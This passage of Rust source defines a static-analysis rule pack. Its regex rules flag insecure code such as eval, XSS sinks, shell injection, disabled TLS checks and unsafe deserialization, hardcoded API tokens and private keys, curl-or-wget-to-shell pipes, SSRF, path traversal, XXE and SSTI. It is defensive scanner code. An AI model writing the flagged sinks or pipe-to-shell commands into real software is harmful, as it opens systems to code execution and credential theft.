use crate::model::{
    Category, IndexKind, LangGroup, LineScope, Rule, Severity, Tier, EXPANDED_PER_CATEGORY,
};
use crate::rules::{dedupe_key, push_unique, RulePack, RuleSpec};
use rustc_hash::FxHashSet;

use crate::rules::targeted::targeted_rules;

pub struct SecurityRulePack;

impl RulePack for SecurityRulePack {
    fn category(&self) -> Category {
        Category::SecuritySecrets
    }

    fn core_rules(&self) -> Vec<Rule> {
        let c = Category::SecuritySecrets;
        let r = |n: usize,
                 sev: Severity,
                 lg: LangGroup,
                 ik: IndexKind,
                 key: &str,
                 mc: &str,
                 ex: &[&str],
                 scope: LineScope,
                 pat: &str,
                 ci: bool,
                 msg: &str| {
            RuleSpec {
                id: format!("SEC-CORE-{n:03}"),
                category: c,
                tier: Tier::Core,
                severity: sev,
                lang_group: lg,
                index_kind: ik,
                index_key: key,
                must_contain: mc,
                exclude_substrings: ex,
                scope,
                pattern: pat.to_string(),
                case_insensitive: ci,
                message: msg.to_string(),
            }
            .build()
        };

        vec![
            r(
                1,
                Severity::Critical,
                LangGroup::Js,
                IndexKind::Word,
                "eval",
                "eval(",
                &[".eval("],
                LineScope::CodeOnly,
                r"(?:^|[^.\w])\beval\s*\(",
                false,
                "JS/TS dynamic eval() risks code injection",
            ),
            r(
                2,
                Severity::Critical,
                LangGroup::Js,
                IndexKind::Word,
                "function",
                "new function(",
                &[],
                LineScope::CodeOnly,
                r"\bnew\s+Function\s*\(",
                false,
                "Dynamic Function constructor risks code injection",
            ),
            r(
                3,
                Severity::High,
                LangGroup::Js,
                IndexKind::Word,
                "innerhtml",
                "innerhtml",
                &[],
                LineScope::CodeOnly,
                r"\.innerHTML\s*\+?=",
                false,
                "Direct innerHTML assignment risks DOM XSS",
            ),
            r(
                4,
                Severity::High,
                LangGroup::Js,
                IndexKind::Word,
                "outerhtml",
                "outerhtml",
                &[],
                LineScope::CodeOnly,
                r"\.outerHTML\s*\+?=",
                false,
                "Direct outerHTML assignment risks DOM XSS",
            ),
            r(
                5,
                Severity::High,
                LangGroup::Js,
                IndexKind::Word,
                "write",
                "document.write",
                &[],
                LineScope::CodeOnly,
                r"\bdocument\.write(?:ln)?\s*\(",
                false,
                "document.write() risks DOM XSS",
            ),
            r(
                6,
                Severity::High,
                LangGroup::Vue,
                IndexKind::Word,
                "html",
                "v-html",
                &[],
                LineScope::CodeOnly,
                r"\bv-html\s*=",
                false,
                "Vue v-html renders unescaped HTML and risks XSS",
            ),
            r(
                7,
                Severity::High,
                LangGroup::Js,
                IndexKind::Word,
                "dangerouslysetinnerhtml",
                "dangerouslysetinnerhtml",
                &[],
                LineScope::CodeOnly,
                r"\bdangerouslySetInnerHTML\b",
                false,
                "React dangerouslySetInnerHTML unescaped HTML sink",
            ),
            r(
                8,
                Severity::High,
                LangGroup::Svelte,
                IndexKind::Substr,
                "{@html",
                "{@html",
                &[],
                LineScope::CodeOnly,
                r"\{@html\s+",
                false,
                "Svelte {@html} renders unescaped HTML and risks XSS",
            ),
            r(
                9,
                Severity::Critical,
                LangGroup::Js,
                IndexKind::Word,
                "exec",
                "exec",
                &[],
                LineScope::CodeOnly,
                r"\bexec(?:Sync)?\s*\(\s*`[^`]*\$\{",
                false,
                "Template interpolation in child_process exec/execSync risks command injection",
            ),
            r(
                10,
                Severity::High,
                LangGroup::Js,
                IndexKind::Word,
                "shell",
                "shell:",
                &[],
                LineScope::CodeOnly,
                r"\bshell\s*:\s*true\b",
                false,
                "Spawning child process with shell: true widens command injection",
            ),
            r(
                11,
                Severity::Critical,
                LangGroup::Js,
                IndexKind::Word,
                "rejectunauthorized",
                "rejectunauthorized",
                &[],
                LineScope::CodeOnly,
                r"\brejectUnauthorized\s*:\s*false\b",
                false,
                "TLS certificate verification disabled (rejectUnauthorized: false)",
            ),
            r(
                12,
                Severity::Critical,
                LangGroup::All,
                IndexKind::Word,
                "node_tls_reject_unauthorized",
                "node_tls_reject_unauthorized",
                &[],
                LineScope::AllLines,
                r#"NODE_TLS_REJECT_UNAUTHORIZED\s*[=:]\s*['"]?0"#,
                false,
                "Global Node TLS verification disabled",
            ),
            r(
                13,
                Severity::Critical,
                LangGroup::Js,
                IndexKind::Word,
                "nodeintegration",
                "nodeintegration",
                &[],
                LineScope::CodeOnly,
                r"\bnodeIntegration\s*:\s*true\b",
                false,
                "Electron nodeIntegration: true exposes Node APIs to renderer",
            ),
            r(
                14,
                Severity::Critical,
                LangGroup::Js,
                IndexKind::Word,
                "contextisolation",
                "contextisolation",
                &[],
                LineScope::CodeOnly,
                r"\bcontextIsolation\s*:\s*false\b",
                false,
                "Electron contextIsolation: false weakens renderer isolation",
            ),
            r(
                15,
                Severity::Critical,
                LangGroup::Js,
                IndexKind::Word,
                "websecurity",
                "websecurity",
                &[],
                LineScope::CodeOnly,
                r"\bwebSecurity\s*:\s*false\b",
                false,
                "Electron webSecurity: false disables same-origin policy",
            ),
            r(
                16,
                Severity::High,
                LangGroup::Js,
                IndexKind::Word,
                "sandbox",
                "sandbox:",
                &[],
                LineScope::CodeOnly,
                r"\bsandbox\s*:\s*false\b",
                false,
                "Electron renderer sandbox explicitly disabled",
            ),
            r(
                17,
                Severity::Critical,
                LangGroup::All,
                IndexKind::Substr,
                "akia",
                "akia",
                &["example"],
                LineScope::AllLines,
                r"\bAKIA[0-9A-Z]{16}\b",
                false,
                "Potential hardcoded AWS Access Key ID",
            ),
            r(
                18,
                Severity::Critical,
                LangGroup::All,
                IndexKind::Substr,
                "ghp_",
                "ghp_",
                &["example"],
                LineScope::AllLines,
                r"\bghp_[A-Za-z0-9]{30,}\b",
                false,
                "Potential hardcoded GitHub personal access token",
            ),
            r(
                19,
                Severity::Critical,
                LangGroup::All,
                IndexKind::Substr,
                "github_pat_",
                "github_pat_",
                &["example"],
                LineScope::AllLines,
                r"\bgithub_pat_[A-Za-z0-9_]{30,}\b",
                false,
                "Potential hardcoded GitHub fine-grained token",
            ),
            r(
                20,
                Severity::Critical,
                LangGroup::All,
                IndexKind::Substr,
                "sk-",
                "sk-",
                &["example", "sk-test", "sk-xxx", "sk-your"],
                LineScope::AllLines,
                r"\bsk-(?:proj-|live-|ant-(?:api\d+-)?)?[A-Za-z0-9_-]{24,}\b",
                false,
                "Potential hardcoded OpenAI/Stripe/Anthropic secret key",
            ),
            r(
                21,
                Severity::Critical,
                LangGroup::All,
                IndexKind::Substr,
                "xox",
                "xox",
                &["example"],
                LineScope::AllLines,
                r"\bxox[baprs]-[A-Za-z0-9-]{10,}\b",
                false,
                "Potential hardcoded Slack token",
            ),
            r(
                22,
                Severity::Critical,
                LangGroup::All,
                IndexKind::Substr,
                "aiza",
                "aiza",
                &["example"],
                LineScope::AllLines,
                r"\bAIza[0-9A-Za-z_-]{35}\b",
                false,
                "Potential hardcoded Google API key",
            ),
            r(
                23,
                Severity::Critical,
                LangGroup::All,
                IndexKind::Substr,
                "private key-----",
                "private key-----",
                &[],
                LineScope::AllLines,
                r"-----BEGIN (?:RSA |EC |DSA |OPENSSH |ENCRYPTED )?PRIVATE KEY-----",
                false,
                "Embedded PEM private key material",
            ),
            r(
                24,
                Severity::High,
                LangGroup::All,
                IndexKind::Substr,
                "eyjhbg",
                "eyjhbg",
                &[],
                LineScope::AllLines,
                r"\beyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\b",
                false,
                "Hardcoded JWT token literal",
            ),
            r(
                25,
                Severity::Critical,
                LangGroup::Python,
                IndexKind::Word,
                "pickle",
                "pickle.load",
                &[],
                LineScope::CodeOnly,
                r"\bpickle\.loads?\s*\(",
                false,
                "Python pickle deserialization allows arbitrary code execution",
            ),
            r(
                26,
                Severity::Critical,
                LangGroup::Python,
                IndexKind::Word,
                "yaml",
                "yaml.load(",
                &["safeloader", "csafeloader"],
                LineScope::CodeOnly,
                r"\byaml\.load\s*\(",
                false,
                "Python yaml.load() without SafeLoader risks arbitrary code execution",
            ),
            r(
                27,
                Severity::Critical,
                LangGroup::Python,
                IndexKind::Word,
                "shell",
                "shell=true",
                &[],
                LineScope::CodeOnly,
                r"\bshell\s*=\s*True\b",
                false,
                "Python subprocess with shell=True risks command injection",
            ),
            r(
                28,
                Severity::Critical,
                LangGroup::Python,
                IndexKind::Word,
                "verify",
                "verify=false",
                &[],
                LineScope::CodeOnly,
                r"\bverify\s*=\s*False\b",
                false,
                "Python requests with verify=False disables TLS verification",
            ),
            r(
                29,
                Severity::Critical,
                LangGroup::Go,
                IndexKind::Word,
                "insecureskipverify",
                "insecureskipverify",
                &[],
                LineScope::CodeOnly,
                r"\bInsecureSkipVerify\s*:\s*true\b",
                false,
                "Go TLS InsecureSkipVerify: true disables certificate validation",
            ),
            r(
                30,
                Severity::Critical,
                LangGroup::Rust,
                IndexKind::Word,
                "danger_accept_invalid_certs",
                "danger_accept_invalid_certs",
                &[],
                LineScope::CodeOnly,
                r"\bdanger_accept_invalid_certs\s*\(\s*true\s*\)",
                false,
                "Rust reqwest danger_accept_invalid_certs(true) disables TLS checks",
            ),
            r(
                31,
                Severity::Critical,
                LangGroup::C,
                IndexKind::Word,
                "strcpy",
                "strcpy(",
                &[],
                LineScope::CodeOnly,
                r"\bstrcpy\s*\(",
                false,
                "C/C++ unbounded buffer copy risks stack/heap overflow",
            ),
            r(
                32,
                Severity::Critical,
                LangGroup::CSharp,
                IndexKind::Word,
                "binaryformatter",
                "binaryformatter",
                &[],
                LineScope::CodeOnly,
                r"\bBinaryFormatter\b",
                false,
                "C# BinaryFormatter is insecure for deserialization",
            ),
            r(
                33,
                Severity::Critical,
                LangGroup::Java,
                IndexKind::Word,
                "objectinputstream",
                "objectinputstream",
                &[],
                LineScope::CodeOnly,
                r"\bObjectInputStream\b",
                false,
                "Java ObjectInputStream deserialization risks RCE",
            ),
            r(
                34,
                Severity::Critical,
                LangGroup::Php,
                IndexKind::Word,
                "unserialize",
                "unserialize(",
                &[],
                LineScope::CodeOnly,
                r"\bunserialize\s*\(\s*\$",
                false,
                "PHP unserialize() on dynamic input risks object injection/RCE",
            ),
            r(
                35,
                Severity::Critical,
                LangGroup::Ruby,
                IndexKind::Word,
                "marshal",
                "marshal.load",
                &[],
                LineScope::CodeOnly,
                r"\bMarshal\.load\s*\(",
                false,
                "Ruby Marshal.load risks arbitrary code execution",
            ),
            r(
                36,
                Severity::Critical,
                LangGroup::Solidity,
                IndexKind::Word,
                "delegatecall",
                "delegatecall",
                &[],
                LineScope::CodeOnly,
                r"\.delegatecall\s*\(",
                false,
                "Solidity delegatecall executes untrusted code in caller storage context",
            ),
            r(
                37,
                Severity::Critical,
                LangGroup::Solidity,
                IndexKind::Word,
                "selfdestruct",
                "selfdestruct",
                &[],
                LineScope::CodeOnly,
                r"\bselfdestruct\s*\(",
                false,
                "Solidity selfdestruct destroys contract and forces ETH transfer",
            ),
            r(
                38,
                Severity::High,
                LangGroup::Kotlin,
                IndexKind::Word,
                "addjavascriptinterface",
                "addjavascriptinterface",
                &[],
                LineScope::CodeOnly,
                r"\baddJavascriptInterface\s*\(",
                false,
                "Android WebView JS bridge exposure",
            ),
            r(
                39,
                Severity::High,
                LangGroup::Markup,
                IndexKind::Word,
                "nsallowsarbitraryloads",
                "nsallowsarbitraryloads",
                &["<false"],
                LineScope::CodeOnly,
                r"NSAllowsArbitraryLoads",
                false,
                "iOS/macOS App Transport Security disabled",
            ),
            r(
                40,
                Severity::Critical,
                LangGroup::Shell,
                IndexKind::Word,
                "curl",
                "|",
                &[],
                LineScope::CodeOnly,
                r"\bcurl\b[^\n|]*\|\s*(?:sudo\s+)?(?:ba|da|z)?sh\b",
                false,
                "Piping remote curl output directly into shell",
            ),
            r(
                41,
                Severity::High,
                LangGroup::Shell,
                IndexKind::Word,
                "chmod",
                "777",
                &[],
                LineScope::CodeOnly,
                r"\bchmod\s+(?:-R\s+)?(?:777|0777|a\+rwx)\b",
                false,
                "World-writable chmod 777 permissions",
            ),
            r(
                42,
                Severity::High,
                LangGroup::Iac,
                IndexKind::Word,
                "root",
                "user root",
                &[],
                LineScope::CodeOnly,
                r"^\s*USER\s+root\b",
                true,
                "Dockerfile explicitly switches to root user",
            ),
            r(
                43,
                Severity::High,
                LangGroup::Iac,
                IndexKind::Substr,
                "0.0.0.0/0",
                "0.0.0.0/0",
                &[],
                LineScope::CodeOnly,
                r#"['"]0\.0\.0\.0/0['"]"#,
                false,
                "IaC security group open to entire internet (0.0.0.0/0)",
            ),
            r(
                44,
                Severity::High,
                LangGroup::Js,
                IndexKind::Word,
                "origin",
                "access-control-allow-origin",
                &[],
                LineScope::CodeOnly,
                r#"Access-Control-Allow-Origin['"]?\s*[:,]\s*['"]\*['"]"#,
                true,
                "Wildcard CORS Access-Control-Allow-Origin: *",
            ),
            r(
                45,
                Severity::High,
                LangGroup::Js,
                IndexKind::Word,
                "postmessage",
                "postmessage(",
                &[],
                LineScope::CodeOnly,
                r#"\.postMessage\s*\([^,]+,\s*['"]\*['"]"#,
                false,
                "postMessage with wildcard targetOrigin '*'",
            ),
            r(
                46,
                Severity::High,
                LangGroup::All,
                IndexKind::Substr,
                "javascript:",
                "javascript:",
                &[],
                LineScope::CodeOnly,
                r#"['"]javascript:"#,
                true,
                "javascript: URI scheme risks XSS",
            ),
            r(
                47,
                Severity::High,
                LangGroup::Js,
                IndexKind::Word,
                "createhash",
                "createhash(",
                &[],
                LineScope::CodeOnly,
                r#"\bcreateHash\s*\(\s*['"](?:md5|sha1)['"]"#,
                true,
                "Weak cryptographic hash (MD5/SHA1)",
            ),
            r(
                48,
                Severity::High,
                LangGroup::Js,
                IndexKind::Word,
                "__proto__",
                "__proto__",
                &[],
                LineScope::CodeOnly,
                r"\b__proto__\b",
                false,
                "Direct __proto__ access risks prototype pollution",
            ),
            r(
                49,
                Severity::Medium,
                LangGroup::All,
                IndexKind::Substr,
                "http://",
                "http://",
                &[
                    "localhost",
                    "127.0.0.1",
                    "0.0.0.0",
                    "::1",
                    "example.com",
                    "w3.org",
                    "schemas.",
                    "adobe.com",
                    "purl.org",
                    "apache.org",
                    "192.0.2.",
                    "198.51.100.",
                ],
                LineScope::CodeOnly,
                r"http://[a-z0-9.-]+\.[a-z]{2,}",
                true,
                "Plaintext HTTP external URL (prefer HTTPS)",
            ),
            r(
                50,
                Severity::High,
                LangGroup::GdScript,
                IndexKind::Word,
                "execute",
                "os.execute(",
                &[],
                LineScope::CodeOnly,
                r"\bOS\.execute\s*\(",
                false,
                "Godot OS.execute runs external command — validate args",
            ),
        ]
    }

    fn expanded_rules(&self, core: &[Rule]) -> Vec<Rule> {
        // Swap the lowest-value tail of the generated matrix for hand-written sink rules, which
        // keeps the per-category total and every other generated rule ID unchanged.
        let mut targeted = targeted_sink_rules();
        targeted.extend(targeted_rules(Category::SecuritySecrets));
        let mut rules = generated_rules(core);
        rules.truncate(EXPANDED_PER_CATEGORY - targeted.len());
        rules.extend(targeted);
        rules
    }
}

/// High-signal sinks the generated matrix does not reach. A rule only fires when its `index_key`
/// token is present in the file, so each function needs its own rule rather than an alternation.
fn targeted_sink_rules() -> Vec<Rule> {
    const PIPE_TO_SHELL: &str = r"[^\n|]*\|\s*(?:sudo\s+)?(?:ba|da|z)?sh\b";
    // First argument is an f-string, a variable, or a literal combined with other data.
    const DYNAMIC_ARG: &str =
        r#"\s*\(\s*(?:[fF]["']|[A-Za-z_]\w*\s*[,)+%.\[(]|["'][^"'\n]*["']\s*(?:%|\+|\.format))"#;
    const PIPED: &str = "Piping remote download/curl output directly into shell";

    let defs: Vec<(LangGroup, &str, &str, String, bool, &str)> = vec![
        (LangGroup::Python, "eval", "eval(", r#"(?:^|[^.\w])eval\s*\(\s*[^'")\s]"#.into(), false, "Python dynamic eval() risks code injection"),
        (LangGroup::Python, "exec", "exec(", r#"(?:^|[^.\w])exec\s*\(\s*[^'")\s]"#.into(), false, "Python dynamic exec() risks code injection"),
        (LangGroup::Python, "system", "os.system(", format!(r"\bos\.system{DYNAMIC_ARG}"), false, "Python os.system() with dynamic input risks command injection"),
        (LangGroup::Python, "popen", "os.popen(", format!(r"\bos\.popen{DYNAMIC_ARG}"), false, "Python os.popen() with dynamic input risks command injection"),
        (LangGroup::C, "gets", "gets(", r"\bgets\s*\(".into(), false, "C gets() unbounded buffer copy always risks overflow"),
        (LangGroup::C, "strcat", "strcat(", r"\bstrcat\s*\(".into(), false, "C strcat() unbounded buffer copy risks overflow"),
        (LangGroup::C, "sprintf", "sprintf(", r"\bsprintf\s*\(".into(), false, "C sprintf() unbounded buffer copy risks overflow"),
        (LangGroup::Shell, "wget", "|", format!(r"\bwget\b{PIPE_TO_SHELL}"), false, PIPED),
        (LangGroup::Iac, "curl", "|", format!(r"\bcurl\b{PIPE_TO_SHELL}"), false, PIPED),
        (LangGroup::Iac, "wget", "|", format!(r"\bwget\b{PIPE_TO_SHELL}"), false, PIPED),
        (LangGroup::Config, "curl", "|", format!(r"\bcurl\b{PIPE_TO_SHELL}"), false, PIPED),
        (LangGroup::Config, "wget", "|", format!(r"\bwget\b{PIPE_TO_SHELL}"), false, PIPED),
        (LangGroup::Iac, "env", "env ", r#"^\s*ENV\s+\w*(?:TOKEN|SECRET|PASSWORD|PASSWD|API_?KEY|PRIVATE_?KEY)\w*[=\s]\s*["']?[^\s"'$/]{6,}"#.into(), true, "Dockerfile ENV bakes a hardcoded credential into image layers"),
    ];
    defs.into_iter()
        .enumerate()
        .map(
            |(i, (lang_group, key, must_contain, pattern, ci, message))| {
                RuleSpec {
                    id: format!("SEC-EXT-{:03}", i + 1),
                    category: Category::SecuritySecrets,
                    tier: Tier::Expanded,
                    severity: Severity::Critical,
                    lang_group,
                    index_kind: IndexKind::Word,
                    index_key: key,
                    must_contain,
                    exclude_substrings: &[],
                    scope: LineScope::CodeOnly,
                    pattern,
                    case_insensitive: ci,
                    message: message.to_string(),
                }
                .build()
            },
        )
        .collect()
}

fn generated_rules(core: &[Rule]) -> Vec<Rule> {
    let c = Category::SecuritySecrets;
    let mut out = Vec::with_capacity(EXPANDED_PER_CATEGORY);
    let mut seen: FxHashSet<String> = core.iter().map(dedupe_key).collect();
    let mut seq: usize = 1;

    let mut add_ex = |sev: Severity,
                      lg: LangGroup,
                      ik: IndexKind,
                      key: &str,
                      mc: &str,
                      ex: &[&str],
                      scope: LineScope,
                      pat: String,
                      ci: bool,
                      msg: String|
     -> bool {
        let id = format!("SEC-EXP-{seq:05}");
        seq += 1;
        push_unique(
            &mut out,
            &mut seen,
            EXPANDED_PER_CATEGORY,
            RuleSpec {
                id,
                category: c,
                tier: Tier::Expanded,
                severity: sev,
                lang_group: lg,
                index_kind: ik,
                index_key: key,
                must_contain: mc,
                exclude_substrings: ex,
                scope,
                pattern: pat,
                case_insensitive: ci,
                message: msg,
            }
            .build(),
        )
    };

    type ModernSecretDef<'a> = (&'a str, &'a str, &'a [&'a str], &'a str, bool, &'a str);
    type TargetedRuleDef<'a> = (
        Severity,
        LangGroup,
        IndexKind,
        &'a str,
        &'a str,
        &'a [&'a str],
        &'a str,
        bool,
        &'a str,
    );
    // Section 1: Modern secret prefixes (cross-language, AllLines)
    let modern_secrets: &[ModernSecretDef<'_>] = &[
        (
            "sk-ant-",
            "sk-ant-",
            &["example", "your-", "xxx"],
            r"\bsk-ant-(?:api\d+-)?[A-Za-z0-9_-]{20,}\b",
            false,
            "Potential hardcoded Anthropic API key (sk-ant-)",
        ),
        (
            "xai-",
            "xai-",
            &["example", "your-", "xxx"],
            r"\bxai-[A-Za-z0-9_-]{20,}\b",
            false,
            "Potential hardcoded xAI API key (xai-)",
        ),
        (
            "hf_",
            "hf_",
            &["example", "your_", "xxx"],
            r"\bhf_[A-Za-z0-9]{20,}\b",
            false,
            "Potential hardcoded Hugging Face access token (hf_)",
        ),
        (
            "npm_",
            "npm_",
            &["example", "your_", "xxx"],
            r"\bnpm_[A-Za-z0-9]{30,}\b",
            false,
            "Potential hardcoded npm access token (npm_)",
        ),
        (
            "pypi-",
            "pypi-",
            &["example", "your-", "xxx"],
            r"\bpypi-[A-Za-z0-9_-]{30,}\b",
            false,
            "Potential hardcoded PyPI API token (pypi-)",
        ),
        (
            "glpat-",
            "glpat-",
            &["example", "your-", "xxx"],
            r"\bglpat-[A-Za-z0-9_-]{20,}\b",
            false,
            "Potential hardcoded GitLab personal access token (glpat-)",
        ),
        (
            "dop_v1_",
            "dop_v1_",
            &["example", "xxx"],
            r"\bdop_v1_[a-f0-9]{64}\b",
            false,
            "Potential hardcoded DigitalOcean personal access token (dop_v1_)",
        ),
        (
            "sg.",
            "sg.",
            &["example", "xxx"],
            r"\bSG\.[A-Za-z0-9_-]{16,}\.[A-Za-z0-9_-]{20,}\b",
            false,
            "Potential hardcoded SendGrid API key (SG.)",
        ),
        (
            "asia",
            "asia",
            &["example"],
            r"\bASIA[0-9A-Z]{16}\b",
            false,
            "Potential hardcoded AWS temporary access key ID (ASIA)",
        ),
        (
            "gho_",
            "gho_",
            &["example"],
            r"\bgho_[A-Za-z0-9]{30,}\b",
            false,
            "Potential hardcoded GitHub OAuth access token (gho_)",
        ),
        (
            "ghs_",
            "ghs_",
            &["example"],
            r"\bghs_[A-Za-z0-9]{30,}\b",
            false,
            "Potential hardcoded GitHub server-to-server token (ghs_)",
        ),
        (
            "ghr_",
            "ghr_",
            &["example"],
            r"\bghr_[A-Za-z0-9]{30,}\b",
            false,
            "Potential hardcoded GitHub refresh token (ghr_)",
        ),
        (
            "rk_live_",
            "rk_live_",
            &["example"],
            r"\brk_live_[0-9A-Za-z]{20,}\b",
            false,
            "Potential hardcoded Stripe restricted live secret key (rk_live_)",
        ),
        (
            "hooks.slack.com/services/",
            "hooks.slack.com/services/",
            &["example", "t00000000"],
            r"https://hooks\.slack\.com/services/T[A-Z0-9]+/B[A-Z0-9]+/[A-Za-z0-9]+",
            false,
            "Potential hardcoded Slack incoming webhook URL",
        ),
        (
            "pgp private key block",
            "pgp private key block",
            &[],
            r"-----BEGIN PGP PRIVATE KEY BLOCK-----",
            false,
            "Embedded PGP private key block material",
        ),
    ];
    for (key, mc, ex, pat, ci, msg) in modern_secrets {
        if !add_ex(
            Severity::Critical,
            LangGroup::All,
            IndexKind::Substr,
            key,
            mc,
            ex,
            LineScope::AllLines,
            (*pat).to_string(),
            *ci,
            (*msg).to_string(),
        ) {
            return out;
        }
    }

    // Section 2: High-signal expanded vulnerability classes (SSRF, Path Traversal, XXE, SSTI,
    // Open Redirect, Weak PRNG, SQLi, PowerShell/Batch hazards, CSRF, ReDoS, Container USER 0)
    let targeted: &[TargetedRuleDef<'_>] = &[
            // SSRF (CWE-918)
            (Severity::High, LangGroup::Js, IndexKind::Word, "fetch", "req.", &[], r"\bfetch\s*\([^\n]{0,60}req\.(?:query|body|params)\b", false, "Potential SSRF: untrusted request URL passed to fetch()"),
            (Severity::High, LangGroup::Js, IndexKind::Word, "axios", "req.", &[], r"\baxios(?:\.(?:get|post|put|request))?\s*\([^\n]{0,60}req\.(?:query|body|params)\b", false, "Potential SSRF: untrusted request URL passed to axios"),
            (Severity::High, LangGroup::Python, IndexKind::Word, "requests", "request.", &[], r"\brequests\.(?:get|post|put|delete|head|request)\s*\([^\n]{0,60}request\.", false, "Potential SSRF: untrusted request URL passed to requests"),
            (Severity::High, LangGroup::Python, IndexKind::Word, "urlopen", "request.", &[], r"\burlopen\s*\([^\n]{0,60}request\.", false, "Potential SSRF: untrusted request URL passed to urllib urlopen()"),
            (Severity::High, LangGroup::Go, IndexKind::Word, "http", "url.query", &[], r"\bhttp\.(?:Get|Post|NewRequest)\s*\([^\n]{0,60}URL\.Query\(", false, "Potential SSRF: untrusted query URL passed to Go http client"),
            (Severity::High, LangGroup::Rust, IndexKind::Substr, "reqwest::get", "reqwest::get", &[], r"\breqwest::get\s*\(\s*(?:&?format!|&?url\b|&?target)", false, "Potential SSRF: dynamic URL passed to reqwest::get()"),
            (Severity::High, LangGroup::Java, IndexKind::Word, "openconnection", "getparameter", &[], r"\bnew\s+URL\s*\([^\n]{0,60}getParameter\s*\(", false, "Potential SSRF: untrusted parameter passed to URL.openConnection()"),
            (Severity::High, LangGroup::Php, IndexKind::Word, "curl_exec", "$_", &[], r"\bcurl_setopt\s*\([^\n]{0,60}CURLOPT_URL[^\n]{0,40}\$_(?:GET|POST|REQUEST)", false, "Potential SSRF: untrusted PHP input passed to CURLOPT_URL"),
            // Path traversal (CWE-22)
            (Severity::High, LangGroup::Js, IndexKind::Word, "readfile", "req.", &[], r"\breadFile(?:Sync)?\s*\([^\n]{0,80}req\.(?:query|body|params)\b", false, "Potential path traversal: untrusted request input passed to readFile()"),
            (Severity::High, LangGroup::Js, IndexKind::Word, "sendfile", "req.", &[], r"\bsendFile\s*\([^\n]{0,80}req\.(?:query|body|params)\b", false, "Potential path traversal: untrusted request input passed to sendFile()"),
            (Severity::High, LangGroup::Js, IndexKind::Word, "join", "req.", &[], r"\bpath\.(?:join|resolve)\s*\([^\n]{0,80}req\.(?:query|body|params)\b", false, "Potential path traversal: untrusted request input passed to path.join/resolve()"),
            (Severity::High, LangGroup::Python, IndexKind::Word, "send_file", "request.", &[], r"\bsend_file\s*\([^\n]{0,80}request\.", false, "Potential path traversal: untrusted request input passed to send_file()"),
            (Severity::High, LangGroup::Python, IndexKind::Word, "open", "request.", &[], r"\bopen\s*\([^\n]{0,60}request\.(?:args|form|values|json)", false, "Potential path traversal: untrusted request input passed to open()"),
            (Severity::High, LangGroup::Go, IndexKind::Word, "servefile", "r.", &[], r"\bhttp\.ServeFile\s*\([^\n]{0,80}r\.(?:URL|FormValue)", false, "Potential path traversal: untrusted request path passed to http.ServeFile()"),
            (Severity::High, LangGroup::Java, IndexKind::Word, "file", "getparameter", &[], r"\bnew\s+File(?:InputStream)?\s*\([^\n]{0,80}getParameter\s*\(", false, "Potential path traversal: untrusted parameter passed to File constructor"),
            (Severity::High, LangGroup::Php, IndexKind::Substr, "file_get_contents", "$_", &[], r"\bfile_get_contents\s*\([^\n]{0,60}\$_(?:GET|POST|REQUEST)", false, "Potential path traversal/SSRF: untrusted input in file_get_contents()"),
            // XXE (CWE-611)
            (Severity::Critical, LangGroup::Java, IndexKind::Word, "documentbuilderfactory", "documentbuilderfactory", &["disallow-doctype-decl"], r"\bDocumentBuilderFactory\.newInstance\s*\(", false, "Potential XXE: verify DocumentBuilderFactory disables DTD and external entities"),
            (Severity::Critical, LangGroup::Java, IndexKind::Word, "setexpandentityreferences", "true", &[], r"\bsetExpandEntityReferences\s*\(\s*true\s*\)", false, "XXE risk: XML parser explicitly expands external entity references"),
            (Severity::Critical, LangGroup::Python, IndexKind::Word, "resolve_entities", "true", &[], r"\bresolve_entities\s*=\s*True\b", false, "XXE risk: lxml parser enables resolve_entities=True"),
            (Severity::High, LangGroup::Python, IndexKind::Substr, "elementtree", "fromstring", &["defusedxml"], r"\b(?:xml\.etree\.ElementTree|ET)\.(?:parse|fromstring)\s*\(", false, "Potential XXE: stdlib xml.etree.ElementTree is vulnerable to entity expansion (prefer defusedxml)"),
            (Severity::Critical, LangGroup::Php, IndexKind::Word, "libxml_disable_entity_loader", "false", &[], r"\blibxml_disable_entity_loader\s*\(\s*false\s*\)", false, "XXE risk: PHP libxml_disable_entity_loader(false) permits external entities"),
            (Severity::Critical, LangGroup::Php, IndexKind::Word, "libxml_noent", "libxml_noent", &[], r"\bLIBXML_NOENT\b", false, "XXE risk: PHP LIBXML_NOENT enables external entity substitution"),
            (Severity::Critical, LangGroup::CSharp, IndexKind::Word, "dtdprocessing", "parse", &[], r"\bDtdProcessing\.Parse\b", false, "XXE risk: C# XML reader enables DtdProcessing.Parse"),
            (Severity::Critical, LangGroup::Js, IndexKind::Word, "noent", "true", &[], r"\bnoent\s*:\s*true\b", false, "XXE risk: libxmljs noent: true enables external entity expansion"),
            // SSTI (CWE-1336)
            (Severity::Critical, LangGroup::Python, IndexKind::Word, "render_template_string", "render_template_string", &[], r"\brender_template_string\s*\(", false, "Potential SSTI: server-side template injection via render_template_string()"),
            (Severity::Critical, LangGroup::Python, IndexKind::Word, "template", "request.", &[], r"\bTemplate\s*\([^\n]{0,60}request\.", false, "Potential SSTI: untrusted request input compiled as Jinja/Mako Template"),
            (Severity::Critical, LangGroup::Js, IndexKind::Word, "render", "req.", &[], r"\b(?:ejs|pug|nunjucks)\.(?:render|renderString)\s*\([^\n]{0,60}req\.", false, "Potential SSTI: untrusted request input rendered as server template"),
            (Severity::Critical, LangGroup::Js, IndexKind::Word, "handlebars", "compile", &[], r"\bHandlebars\.compile\s*\([^\n]{0,60}req\.", false, "Potential SSTI: untrusted request input passed to Handlebars.compile()"),
            (Severity::Critical, LangGroup::Java, IndexKind::Word, "velocity", "evaluate", &[], r"\bVelocity\.evaluate\s*\(", false, "Potential SSTI: Apache Velocity template evaluate() on dynamic input"),
            (Severity::Critical, LangGroup::Ruby, IndexKind::Word, "erb", "params", &[], r"\bERB\.new\s*\([^\n]{0,60}params\[", false, "Potential SSTI: untrusted Rails params compiled via ERB.new()"),
            (Severity::Critical, LangGroup::Php, IndexKind::Word, "createTemplate", "$_", &[], r"\bcreateTemplate\s*\([^\n]{0,60}\$_(?:GET|POST|REQUEST)", false, "Potential SSTI: untrusted PHP input passed to template createTemplate()"),
            // Open Redirect (CWE-601)
            (Severity::Medium, LangGroup::Js, IndexKind::Word, "redirect", "req.", &[], r"\bres\.redirect\s*\([^\n]{0,80}req\.(?:query|params|body)\b", false, "Potential open redirect: untrusted request input passed to res.redirect()"),
            (Severity::Medium, LangGroup::Python, IndexKind::Word, "redirect", "request.", &[], r"\bredirect\s*\([^\n]{0,60}request\.(?:args|GET|POST|form|values)", false, "Potential open redirect: untrusted request input passed to redirect()"),
